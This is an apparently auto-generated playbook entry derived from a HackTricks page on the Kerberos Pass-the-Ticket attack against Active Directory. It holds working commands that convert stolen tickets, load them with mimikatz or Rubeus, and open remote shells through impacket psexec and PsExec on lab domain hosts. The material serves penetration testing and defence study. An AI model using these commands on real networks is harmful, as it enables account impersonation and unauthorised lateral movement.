# Pass the Ticket

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1A1AFAD2ADB3BC5B`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/pass-the-ticket.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/pass-the-ticket.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

In the Pass The Ticket (PTT) attack method, attackers steal a user's authentication ticket instead of their password or hash values. This stolen ticket is then used to impersonate the user, gaining unauthorized access to resources and services within a network. Read: Harvesting tickets from Windows Harvesting tickets from Linux

## Concept

In the Pass The Ticket (PTT) attack method, attackers steal a user's authentication ticket instead of their password or hash values. This stolen ticket is then used to impersonate the user, gaining unauthorized access to resources and services within a network. Read: Harvesting tickets from Windows Harvesting tickets from Linux

## Objective

Reproduce the documented solution for Pass the Ticket and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Swaping Linux and Windows tickets between platforms
- Pass The Ticket Attack
- Pass The Ticket Attack (command 2)

## Tools

python, file, impacket

## Phases

### analysis: **Swaping Linux and Windows tickets between platforms**

The ticket\_converter tool converts ticket formats using just the ticket itself and an output file. In Windows Kekeo can be used.

```bash
python ticket_converter.py velociraptor.ccache velociraptor.kirbi
Converting ccache => kirbi

python ticket_converter.py velociraptor.kirbi velociraptor.ccache
Converting kirbi => ccache
```

**Expected:** output file.

### exploitation: Pass The Ticket Attack

{% code title="Linux" %} {% code title="Windows" %}

```bash
export KRB5CCNAME=/root/impacket-examples/krb5cc_1120601113_ZFxZpK
python psexec.py jurassic.park/trex@labwws02.jurassic.park -k -no-pass
```

### exploitation: Pass The Ticket Attack (command 2)

{% code title="Linux" %} {% code title="Windows" %}

```bash
#Load the ticket in memory using mimikatz or Rubeus
mimikatz.exe "kerberos::ptt [0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi"
.\Rubeus.exe ptt /ticket:[0;28419fe]-2-1-40e00000-trex@krbtgt-JURASSIC.PARK.kirbi
klist #List tickets in cache to cehck that mimikatz has loaded the ticket
.\PsExec.exe -accepteula \\lab-wdc01.jurassic.park cmd
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/pass-the-ticket.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/pass-the-ticket.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
